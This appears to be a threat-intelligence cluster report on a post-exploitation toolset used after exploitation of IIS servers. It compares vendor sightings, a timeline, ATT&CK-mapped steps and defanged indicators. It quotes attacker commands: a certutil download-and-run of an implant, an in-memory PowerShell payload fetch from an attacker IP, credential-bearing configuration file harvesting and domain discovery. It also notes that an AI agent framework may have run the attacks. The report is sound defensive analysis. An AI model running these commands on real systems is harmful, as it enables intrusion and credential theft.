# C-07: NEMESIIS-END output-wrapper toolset

**Cluster confidence:** medium · **CVE:** CVE-2026-142748 · **Last updated:** 2026-12-14

## Bottom line

We assess that the post-exploitation commands that Field Effect and Sophos saw wrapped in one output format are probably (likely, 55–80%) the work of one toolset built for NemesIIS. Each runs through `w3wp.exe` as a `cmd` command that writes output to `%TEMP%\o` and errors to `%TEMP%\e` and ends by appending `NEMESIIS-END` (Sophos also saw it in lower case, `nemesiis-end`) to `%TEMP%\o`. The format wraps discovery commands, a configuration-file harvest, labelled Active Directory discovery, a `1.ps1` download from 45.86.68[.]64 that reached multiple organisations within minutes on 2026-12-10, per-server scripts from a Filebin folder named `nemesiis2026` (Field Effect), and `certutil` downloads from 132.243.175[.]158:8008 of `finalnimagent.exe`, saved as `iis2.exe` and usually run at once, and of a Base64 file decoded to `conhost.exe` (Sophos). Field Effect itself says this "points to a toolset built for NemesIIS that carries an operator from validation through to payload delivery", and also that shared techniques "do not establish that a single threat actor was responsible".

The medium grade covers the activities that carry the `NEMESIIS-END` wrapper, tied by one capability overlap: a wrapper format reported only for this activity, now from two vantage points. The `1.ps1` runs also share a host, 45.86.68[.]64, which Huntress's IOC CSV lists with a `1.ps1` hash (`802d0178…`) and Sophos's with another `1.ps1` hash and a Python second stage; the `FinalNimAgent.exe` URL and hash in Huntress's IOC CSV are the file Sophos saw delivered in the wrapper. Those listings are members (medium: same host and file names, no wrapper reported). One operator is not shown.

- **Evidence base:** at least 3 independent observations: Field Effect's victim telemetry for the `1.ps1` download at "multiple organizations" and for the Filebin script, whose name "differed on each server" (these may overlap in servers), and Sophos's customer telemetry for the `finalnimagent.exe` downloads on "some hosts". The configuration harvest and the Active Directory discovery are not given server counts. Huntress's IOC listings (`1.ps1`, `FinalNimAgent.exe`; vantage not stated) and Sophos's IOC listings (`1.ps1`, the Filebin folder; no date or host count) may be further sightings and are not counted. Field Effect's IOC rows credited to Sophos relay Sophos's sighting and are not counted again.
- **Defined by:** same kit
- **Main alternative:** the wrapper is produced by an AI agent framework or shared automation that several operators run. Field Effect notes that frameworks "such as ARTEX" may let different operators perform nearly identical steps; Sophos says it has confirmed ARTEX in NemesIIS exploitation and that the range of output conventions it saw "suggests that multiple threat actors and researchers are scanning with different exploit tools, likely adapted from public PoC code". The cluster would then describe a common tool, not related operations. Neither vendor has linked this wrapper to ARTEX or to a public PoC.

## Vendor names

_How each source names this activity._

| Source | Name or label used | Link |
| --- | --- | --- |
| Field Effect | No name: "the same output wrapper, ending in NEMESIIS-END" around discovery, the configuration harvest, Active Directory discovery and two script downloads; "a toolset built for NemesIIS" | [Field Effect, Updates 6 and 9, Attribution](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) |
| Sophos | No name: "o and NEMESIIS-END", a "Fixed NemesIIS output filename and completion marker" (Table 1), and the payload commands from 132.243.175[.]158 on port 8008 | [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) |
| Huntress | `1.ps1` from 45.86.68[.]64 (IOC CSV, added 2026-12-11, no description); `FinalNimAgent.exe` from 132.243.175[.]158:8008 (IOC table and CSV, no description) | [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) |

## Timeline (UTC)

_Dated events in time order._

| Time (UTC) | Event | Source | Observation |
| --- | --- | --- | --- |
| by 2026-12-09T21:55Z | Sophos reports `certutil` and `curl` downloads of `finalnimagent.exe` from 132.243.175[.]158:8008, saved as `iis2.exe`, and of a Base64 file decoded to `conhost.exe`, each writing to `o` and `e` and appending `nemesiis-end` (activity times not given; the archived copy of 21:55Z shows the section) | Sophos | ✔ observed (customer telemetry) |
| 2026-12-09T23:40Z | Field Effect Update 3 relays the `iis2.exe` download without naming the vendor; its IOC table credits Sophos | Field Effect | ↪ relayed (Sophos) |
| 2026-12-10, within minutes | Encoded PowerShell in the wrapper tries to download hxxp://45.86.68[.]64/1.ps1 and run it in memory at multiple organisations | Field Effect | ✔ observed (victim telemetry) |
| by 2026-12-10T06:00Z | Field Effect reports the Filebin downloads, the configuration harvest and domain enumeration (Update 6; the archived copy of 2026-12-10T15:07Z shows the wrapper) | Field Effect | ✔ observed (victim telemetry) |
| 2026-12-10 | Huntress's IOC CSV lists `FinalNimAgent.exe` from 132.243.175[.]158:8008 with its SHA-256; Sophos's IOC CSV lists the same URL with a SHA-1, the `filebase64` URL, the `1.ps1` URL with a hash and its Python second stage, and the Filebin folder | Huntress, Sophos | publication (vantage not stated; Sophos: "From Sophos telemetry") |
| 2026-12-11 | Huntress adds `1.ps1` from 45.86.68[.]64 (SHA-256 `802d0178…`) to its IOC CSV | Huntress | publication (vantage not stated) |
| by 2026-12-11T23:20Z | Field Effect reports a labelled Active Directory discovery variant in the same wrapper (Update 9) | Field Effect | ✔ observed (victim telemetry) |

## Attack chain

_One row per step; legend: ✔ observed · ~ inferred · ↪ relayed · blank = not reported_

| Step | ATT&CK | Field Effect | Sophos | Huntress |
| --- | --- | --- | --- | --- |
| NemesIIS exploitation of the IIS worker | T1190 Exploit Public-Facing Application | ~ (Field Effect's assessment of the vector) | ~ (reported as NemesIIS post-exploitation) | |
| Commands run through `w3wp.exe` with output in `%TEMP%\o` and errors in `%TEMP%\e` for read-back, ending `NEMESIIS-END` or `nemesiis-end` | T1059.003 Windows Command Shell; T1074.001 Local Data Staging | ✔ | ✔ | |
| Configuration harvest: `type` of `applicationHost.config`, `administration.config`, `redirection.config`, `metabase.xml`, the .NET `machine.config`, `web.config` and `aspnet.config` (v2.0.50727 and v4.0.30319, 32- and 64-bit) and `C:\inetpub\wwwroot\web.config`, each between `@@<10hex>:<index>:B@@` and `:E@@` markers | T1005 Data from Local System; T1552.001 Credentials In Files | ✔ | | |
| Active Directory discovery: `hostname`, `%USERDOMAIN%`, `%USERDNSDOMAIN%`, `whoami`, `whoami /groups` filtered for Domain Admins, `net user /domain`, `net group "Domain Computers" /domain`, sections labelled `~~D~~`, `~~DNS~~`, `~~W~~`, `~~DA~~`, `~~U~~`, `~~C~~`, `~~END~~` | T1033; T1087.002 Domain Account; T1069.002 Domain Groups; T1018 Remote System Discovery | ✔ | | |
| `start /b cmd /c "certutil.exe -urlcache -f <url>/finalnimagent.exe iis2.exe && start iis2.exe"` (Figure 3, image-read); also `certutil` or `curl` saving it without running it | T1105 Ingress Tool Transfer; T1204.002 Malicious File | | ✔ | ✔ (URL and hash listed) |
| `certutil` download of a Base64 file, decoded to `conhost.exe`, run, encoded file deleted | T1140 Deobfuscate/Decode Files; T1036.005 Match Legitimate Name; T1070.004 File Deletion | | ✔ | |
| `1.ps1` downloaded with `Net.WebClient` and run in memory | T1059.001 PowerShell; T1105 Ingress Tool Transfer | ✔ (attempted) | ✔ (URL and hash listed) | ✔ (host and hash listed) |
| `1.ps1` fetches a Python second stage carrying a build ID, an Ethereum contract and an ETH wallet | T1059.006 Python; T1102.001 Dead Drop Resolver (our reading, not stated) | | ✔ (IOC CSV) | |
| Filebin script saved to `C:\Windows\Temp\p.ps1` and run hidden; files beginning `hdbnljaf` listed 8 seconds later | T1102 Web Service; T1564.003 Hidden Window | ✔ | ✔ (folder and `<x>-NN.ps1` names listed) | |
| On one server, the script compiles C# and lists saved Wi-Fi profiles | T1027.004 Compile After Delivery; T1016.002 Wi-Fi Discovery | ✔ | | |

## Infrastructure

_Defanged indicators only._

| Indicator (defanged) | Role | Hosting | First–last seen | Sources |
| --- | --- | --- | --- | --- |
| 45.86.68[.]64 | payload_host | not stated | 2026-12-10 (first reported 2026-12-10) | Field Effect, Huntress, Sophos |
| hxxp://45.86.68[.]64/1.ps1 | download_url | same host | 2026-12-10 | Field Effect, Sophos |
| hxxps://filebin[.]net/nemesiis2026 and the scripts in it (`<any>.ps1?download=1`, Field Effect; `<x>-NN.ps1`, Sophos) | download_url | Filebin, a public file-sharing service (the folder name is attacker-chosen; emptied within hours) | not reported (first reported 2026-12-10) | Field Effect, Sophos |
| 132.243.175[.]158, 132.243.175[.]158:8008 | payload_host | not stated (Sophos: IP addresses can be reallocated) | not reported (first reported 2026-12-09) | Sophos; Huntress; Field Effect (relaying Sophos) |
| hxxp://132.243.175[.]158:8008/FinalNimAgent.exe, hxxp://132.243.175[.]158:8008/filebase64 | download_url | same host | not reported (first reported 2026-12-10 as URLs) | Sophos, Huntress (`FinalNimAgent.exe` only) |

## Indicators and detections

- [indicators.md](../indicators.md): C-07 medium: 45.86.68[.]64, the `1.ps1` URL and the `1.ps1` hashes from Huntress (SHA-256 `802d0178…`) and Sophos (SHA-1 `2dcf95bc…`); the Python second stage (`e4df7b41…`), its build ID, Ethereum contract and ETH wallet (these four also carry `ALSO-LINKED: C-02 low`); the Filebin folder and script URLs; `C:\Windows\Temp\p.ps1` and `C:\Windows\Temp\hdbnljaf<any>`; 132.243.175[.]158 and port 8008, the `FinalNimAgent.exe` and `filebase64` URLs, the `FinalNimAgent.exe` hashes (Huntress SHA-256 `7ae476e5…`, Sophos SHA-1 `ffa12db7…`), `finalnimagent.exe`, `iis2.exe`, and the `NEMESIIS-END` and `nemesiis-end` markers. Generic and untagged: filebin[.]net, `conhost.exe`, `%TEMP%\o` and `%TEMP%\e`.
- [detections.md](../detections.md): [D-02](../detections.md#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands) (the `NEMESIIS-END`, `@@…:B@@` and `~~DA~~` strings, domain discovery, decoded PowerShell downloads and `certutil` downloads under `w3wp.exe`); [D-24](../detections.md#d-24-sophos-product-coverage-named-by-sophos) (Sophos names `Troj/NimAgnt-A` among its payload detections; that it covers `FinalNimAgent.exe` is our reading).

## Discrepancies and variants

_Where sources disagree or differ._

| Topic | Source | Says | CONFLICT or VARIANT |
| --- | --- | --- | --- |
| Marker spelling | Field Effect, Sophos | The commands Field Effect reports end `NEMESIIS-END`; Field Effect's Q&A also lists a lower-case `nemesiis-end` without saying where it was seen. Sophos's Table 1 spells it `NEMESIIS-END`, while its text and Figure 3 (image-read) show the payload commands appending `nemesiis-end` | VARIANT |
| Filebin script names | Field Effect, Sophos | Field Effect: `<name>.ps1?download=1`, the name differing on each server; Sophos: `<x>-NN.ps1` "(different values of x)" | VARIANT (same folder, our reading) |
| `1.ps1` and `FinalNimAgent.exe` hashes | Huntress, Sophos | Huntress gives SHA-256 values, Sophos SHA-1 values for the same URLs; the types differ, so the files cannot be compared | Neither (not comparable) |
| Context of `1.ps1` | Huntress | Huntress added `1.ps1` to its IOC CSV in the same update as the unrelated `nms_stage.exe` values, with no description | VARIANT (we do not tie `nms_stage.exe` to this cluster) |

## Possibly related

_Low-confidence links that do not make the activity a member._

| Activity | Evidence | Confidence | Sources |
| --- | --- | --- | --- |
| The `ENDNMSS` web shell toolset ([C-08](C-08-endnmss-webshell-toolset.md)) | Both write command output to `%TEMP%\o` and errors to `%TEMP%\e`; the end marker differs, and Field Effect reads the different markers as "consistent with more than one toolset in use". Single-letter output file names are too common to tie the two | low | [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) |
| Unit 42's "implant named FinalNimAgent, downloaded with certutil" (one of its post-exploitation tool sets) | Same implant name and download tool as Sophos's `finalnimagent.exe`; Unit 42 publishes no URL, host or hash, so the file cannot be compared | low | [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) |
| The EtherHiding Python backdoor ([C-02](C-02-etherhiding-python-backdoor.md)) | `1.ps1`'s Python second stage carries an Ethereum contract and wallet; Huntress's C-02 backdoor is Python that reads its C2 from an Ethereum smart contract. Technique only: Huntress publishes no contract, hash or delivery URL | low | [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys), [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) |

## Open questions and intelligence gaps

- **What `1.ps1` does:** it ran in memory and Field Effect has not recovered it; Huntress and Sophos list hashes without a description. Sophos's note says it fetches a Python second stage, whose contract and wallet roles are not stated.
- **What `FinalNimAgent.exe` and the `conhost.exe` payload do:** Sophos and Huntress list hashes but describe neither.
- **The Filebin scripts:** the folder was emptied within hours and Field Effect has not recovered them; whether `hdbnljaf` files are their output is Field Effect's reading.
- **Scale:** the number of servers per activity is not given beyond "multiple organizations" for `1.ps1` and "some hosts" for the `finalnimagent.exe` downloads.
- **Who wrote the wrapper:** whether an AI framework such as ARTEX, or a public PoC, produces it is not established.

## Sources

- [Field Effect: Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748), Update 6 (2026-12-10), Update 9 (2026-12-11), Payload delivery, Configuration harvest, Hands-on reconnaissance and domain discovery, Attribution, IOC table
- [Sophos: NemesIIS (CVE-2026-142748) exploitation targets ASP.NET machine keys](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys), initial release (2026-12-09: Table 1, Figure 3 and the payload paragraph), and its [IOC CSV](https://github.com/sophoslabs/IoCs/blob/90fa8b34351881764ed3fe5c3557f3a609efd8da/NemesIIS_IOCs_Dec2026.csv) (commits of 2026-12-10 and 2026-12-11)
- [Huntress IOC CSV](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) ([commit 7883a51 and later](https://github.com/huntresslabs/threat-intel/tree/main/2026/2026-12)) for the `1.ps1` hash and the `FinalNimAgent.exe` URL and hash
